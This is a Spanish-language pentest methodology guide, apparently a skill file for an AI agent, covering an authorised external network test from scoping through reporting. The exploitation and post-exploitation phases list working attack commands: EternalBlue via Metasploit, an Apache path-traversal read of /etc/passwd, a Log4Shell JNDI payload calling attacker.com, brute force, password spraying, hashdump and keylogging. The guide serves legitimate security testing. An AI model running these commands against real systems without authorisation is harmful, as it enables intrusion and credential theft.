---
name: performing-external-network-penetration-test
description: Realizar una prueba de penetraci?n integral de la red externa para identificar
  vulnerabilidades en la infraestructura expuesta a Internet mediante la metodolog?a PTES, el reconocimiento,
  el escaneo, la explotación y la elaboraci?n de informes.
domain: cybersecurity
subdomain: penetration-testing
tags:
- external-pentest
- network-security
- PTES
- OSSTMM
- Nmap
- Metasploit
- vulnerability-assessment
- reconnaissance
- exploitation
nist_csf:
- ID.RA-01
- ID.RA-06
- GV.OV-02
- DE.AE-07
mitre_attack:
- T1595
- T1190
- T1059
- T1078
- T1592
---

# Realizar una prueba de penetraci?n de red externa

## Descripci?n general

Una prueba de penetraci?n de red externa simula a un atacante del mundo real que tiene como objetivo los activos de una organizaci?n expuestos a Internet, como firewalls, servidores web, servidores de correo, servidores DNS, gateways VPN y puntos de conexi?n en la nube. El objetivo es identificar vulnerabilidades explotables antes de que lo hagan actores maliciosos, siguiendo marcos como PTES (Penetration Testing Execution Standard), OSSTMM y NIST SP 800-115.


## Cu?ndo utilizarla

- Al realizar evaluaciones de seguridad que incluyan una prueba de penetraci?n de red externa
- Al seguir procedimientos de respuesta a incidentes para eventos de seguridad relacionados
- Al realizar pruebas de seguridad o actividades de auditor?a programadas
- Al validar controles de seguridad mediante pruebas pr?cticas

## Requisitos previos

- Autorizaci?n escrita (documento de reglas de compromiso firmado por el propietario del activo)
- Alcance definido: rangos de IP, dominios, subdominios y exclusiones
- Entorno de pruebas: Kali Linux o Parrot OS con herramientas actualizadas
- VPN o infraestructura de pruebas dedicada para evitar bloqueos de IP
- Coordinaci?n con el SOC/NOC para las ventanas de tiempo

## Fase 1 ? Preparaci?n y definici?n del alcance

### Definir las reglas de compromiso

```
Scope:
  - Target IP ranges: 203.0.113.0/24, 198.51.100.0/24
  - Domains: *.target.com, *.target.io
  - Exclusions: 203.0.113.50 (production DB), *.staging.target.com
  - Testing window: Mon-Fri 22:00-06:00 UTC
  - Emergency contact: SOC Lead — +1-555-0100
  - Authorization ID: PENTEST-2025-EXT-042
```

### Lista de comprobaci?n de la documentaci?n legal

| Documento | Estado | Responsable |
|----------|--------|-------------|
| Acuerdo marco de servicios (MSA) | Firmado | Legal |
| Declaraci?n de trabajo (SOW) | Firmada | PM |
| Reglas de compromiso (RoE) | Firmadas | CISO |
| Carta de inmunidad | Firmada | CTO |
| NDA | Firmado | Legal |
| Certificado de seguro | Verificado | Riesgos |

## Fase 2 ? Reconocimiento (recopilaci?n de informaci?n)

### Reconocimiento pasivo

```bash
# OSINT — Subdomain enumeration
subfinder -d target.com -o subdomains.txt
amass enum -passive -d target.com -o amass_subs.txt
cat subdomains.txt amass_subs.txt | sort -u > all_subs.txt

# DNS record enumeration
dig target.com ANY +noall +answer
dig target.com MX +short
dig target.com NS +short
dig target.com TXT +short

# WHOIS and ASN lookup
whois target.com
whois -h whois.radb.net -- '-i origin AS12345'

# Certificate Transparency log search
curl -s "https://crt.sh/?q=%.target.com&output=json" | jq '.[].name_value' | sort -u

# Google dorking
# site:target.com filetype:pdf
# site:target.com inurl:admin
# site:target.com intitle:"index of"

# Shodan enumeration
shodan search "org:Target Corp" --fields ip_str,port,product
shodan host 203.0.113.10

# Email harvesting
theHarvester -d target.com -b all -l 500 -f theharvester_results

# GitHub/GitLab secret scanning
trufflehog github --org=targetcorp --concurrency=5
gitleaks detect --source=https://github.com/targetcorp/repo
```

### Reconocimiento activo

```bash
# Host discovery — ping sweep
nmap -sn 203.0.113.0/24 -oG ping_sweep.gnmap

# TCP SYN scan — top 1000 ports
nmap -sS -sV -O -T4 203.0.113.0/24 -oA tcp_scan

# Full TCP port scan
nmap -sS -p- -T4 --min-rate 1000 203.0.113.0/24 -oA full_tcp

# UDP scan — top 100 ports
nmap -sU --top-ports 100 -T4 203.0.113.0/24 -oA udp_scan

# Service version and script scan
nmap -sV -sC -p 21,22,25,53,80,110,143,443,445,993,995,3389,8080,8443 203.0.113.0/24 -oA service_scan

# SSL/TLS enumeration
sslscan 203.0.113.10:443
testssl.sh --full https://target.com

# Web technology fingerprinting
whatweb -v https://target.com
wappalyzer https://target.com
```

## Fase 3 ? An?lisis de vulnerabilidades

### Escaneo automatizado

```bash
# Nessus scan (via CLI)
nessuscli scan --new --name "External-Pentest-2025" \
  --targets 203.0.113.0/24 \
  --policy "Advanced Network Scan"

# OpenVAS scan
gvm-cli socket --xml '<create_task>
  <name>External Pentest</name>
  <target id="target-uuid"/>
  <config id="daba56c8-73ec-11df-a475-002264764cea"/>
</create_task>'

# Nuclei vulnerability scanner
nuclei -l all_subs.txt -t cves/ -t exposures/ -t misconfigurations/ \
  -severity critical,high -o nuclei_results.txt

# Nikto web server scan
nikto -h https://target.com -output nikto_results.html -Format htm

# Directory and file enumeration
gobuster dir -u https://target.com -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt \
  -x php,asp,aspx,jsp,html,txt -o gobuster_results.txt
feroxbuster -u https://target.com -w /usr/share/seclists/Discovery/Web-Content/raft-large-words.txt \
  --depth 3 -o ferox_results.txt
```

### Validación manual de vulnerabilidades

```bash
# Check for known CVEs on identified services
searchsploit apache 2.4.49
searchsploit openssh 8.2

# Test for default credentials
hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt \
  -P /usr/share/seclists/Passwords/Common-Credentials/top-20-common-SSH-passwords.txt \
  ssh://203.0.113.10 -t 4

# Test VPN endpoints
ike-scan 203.0.113.20
# Check for IKEv1 aggressive mode

# SNMP enumeration
snmpwalk -v2c -c public 203.0.113.30
onesixtyone -c /usr/share/seclists/Discovery/SNMP/snmp-onesixtyone.txt 203.0.113.0/24

# SMTP enumeration
smtp-user-enum -M VRFY -U /usr/share/seclists/Usernames/Names/names.txt -t 203.0.113.25
```

## Fase 4 ? Explotación

### Explotación de servicios de red

```bash
# Metasploit — EternalBlue (MS17-010) example
msfconsole -q
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 203.0.113.15
set LHOST 10.10.14.5
set LPORT 4444
exploit

# Apache RCE — CVE-2021-41773 / CVE-2021-42013
curl -s --path-as-is "https://target.com/cgi-bin/.%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd"

# ProxyShell exploitation (Exchange)
python3 proxyshell_exploit.py -u https://mail.target.com -e admin@target.com

# Log4Shell (CVE-2021-44228) testing
curl -H 'X-Api-Version: ${jndi:ldap://attacker.com/exploit}' https://target.com/api
```

### Explotación de aplicaciones web

```bash
# SQL Injection with sqlmap
sqlmap -u "https://target.com/page?id=1" --batch --dbs --risk=3 --level=5

# XSS payload testing
dalfox url "https://target.com/search?q=test" --skip-bav

# Command injection testing
commix --url="https://target.com/ping?host=127.0.0.1" --batch

# File upload bypass
# Upload PHP shell with double extension: shell.php.jpg
# Test content-type bypass: application/octet-stream -> image/jpeg
```

### Ataques contra contrase?as

```bash
# Brute force RDP
crowbar -b rdp -s 203.0.113.40/32 -u admin -C /usr/share/wordlists/rockyou.txt -n 4

# Spray attack against OWA
sprayhound -U users.txt -p 'Spring2025!' -d target.com -url https://mail.target.com/owa

# Crack captured hashes
hashcat -m 5600 captured_ntlmv2.hash /usr/share/wordlists/rockyou.txt -r /usr/share/hashcat/rules/best64.rule
```

## Fase 5 ? Posexplotación

```bash
# Establish persistence (authorized testing only)
# Meterpreter session
meterpreter> sysinfo
meterpreter> getuid
meterpreter> hashdump
meterpreter> run post/multi/recon/local_exploit_suggester

# Privilege escalation check
# Linux
./linpeas.sh | tee linpeas_output.txt
# Windows
.\winPEAS.exe | tee winpeas_output.txt

# Data exfiltration proof
# Create proof file (DO NOT exfiltrate real sensitive data)
echo "PENTEST-PROOF-$(date +%Y%m%d)" > /tmp/pentest_proof.txt

# Network pivoting through compromised host
# Set up SOCKS proxy via SSH
ssh -D 9050 user@203.0.113.15
proxychains nmap -sT -p 80,443,445 10.0.0.0/24

# Screenshot and evidence collection
meterpreter> screenshot
meterpreter> keyscan_start
```

## Fase 6 ? Elaboraci?n de informes

### Clasificaci?n de hallazgos (CVSS v3.1)

| Gravedad | Rango CVSS | Cantidad | Ejemplo |
|----------|------------|----------|---------|
| Cr?tica | 9.0-10.0 | 2 | RCE mediante Exchange sin aplicar parches (ProxyShell) |
| Alta | 7.0-8.9 | 5 | Inyecci?n SQL en el portal de clientes |
| Media | 4.0-6.9 | 8 | Falta de encabezados de seguridad, TLS 1.0 |
| Baja | 0.1-3.9 | 12 | Divulgaci?n de informaci?n mediante banners del servidor |
| Informativa | 0.0 | 6 | Documentaci?n de puertos abiertos |

### Estructura del informe

```
1. Executive Summary
   - Scope and objectives
   - Key findings summary
   - Risk rating overview
   - Strategic recommendations

2. Technical Findings
   For each finding:
   - Title and CVSS score
   - Affected asset(s)
   - Description and impact
   - Steps to reproduce (with screenshots)
   - Evidence/proof of exploitation
   - Remediation recommendation
   - References (CVE, CWE)

3. Methodology
   - Tools used
   - Testing timeline
   - Frameworks followed (PTES, OWASP)

4. Appendices
   - Full scan results
   - Network diagrams
   - Raw tool output
```

## Matriz de prioridad de remediaci?n

| Prioridad | Plazo | Acci?n |
|----------|-------|--------|
| P1 ? Cr?tica | 24-48 horas | Aplicar parches a las vulnerabilidades de RCE y deshabilitar los paneles de administraci?n expuestos |
| P2 ? Alta | 1-2 semanas | Corregir los fallos de inyecci?n e implementar MFA |
| P3 ? Media | 30 d?as | Reforzar las configuraciones de TLS y a?adir encabezados de seguridad |
| P4 ? Baja | 60-90 d?as | Eliminar los banners de versión y actualizar la documentaci?n |

## Referencia de herramientas

| Herramienta | Prop?sito | Licencia |
|------|---------|---------|
| Nmap | Escaneo de puertos y enumeraci?n de servicios | GPLv2 |
| Metasploit | Marco de explotación | BSD |
| Burp Suite Pro | Pruebas de aplicaciones web | Comercial |
| Nuclei | Escaneo de vulnerabilidades | MIT |
| Subfinder | Enumeraci?n de subdominios | MIT |
| SQLMap | Pruebas de inyecci?n SQL | GPLv2 |
| Nessus | Esc?ner de vulnerabilidades | Comercial |
| Gobuster | Fuerza bruta de directorios | Apache 2.0 |
| Hashcat | Descifrado de contrase?as | MIT |
| theHarvester | Recopilaci?n OSINT de correos y dominios | GPLv2 |

## Referencias

- PTES (Penetration Testing Execution Standard): http://www.pentest-standard.org/
- OWASP Testing Guide v4.2: https://owasp.org/www-project-web-security-testing-guide/
- NIST SP 800-115: Gu?a t?cnica para las pruebas de seguridad de la informaci?n: https://csrc.nist.gov/publications/detail/sp/800-115/final
- OSSTMM v3: https://www.isecom.org/OSSTMM.3.pdf
- MITRE ATT&CK: https://attack.mitre.org/
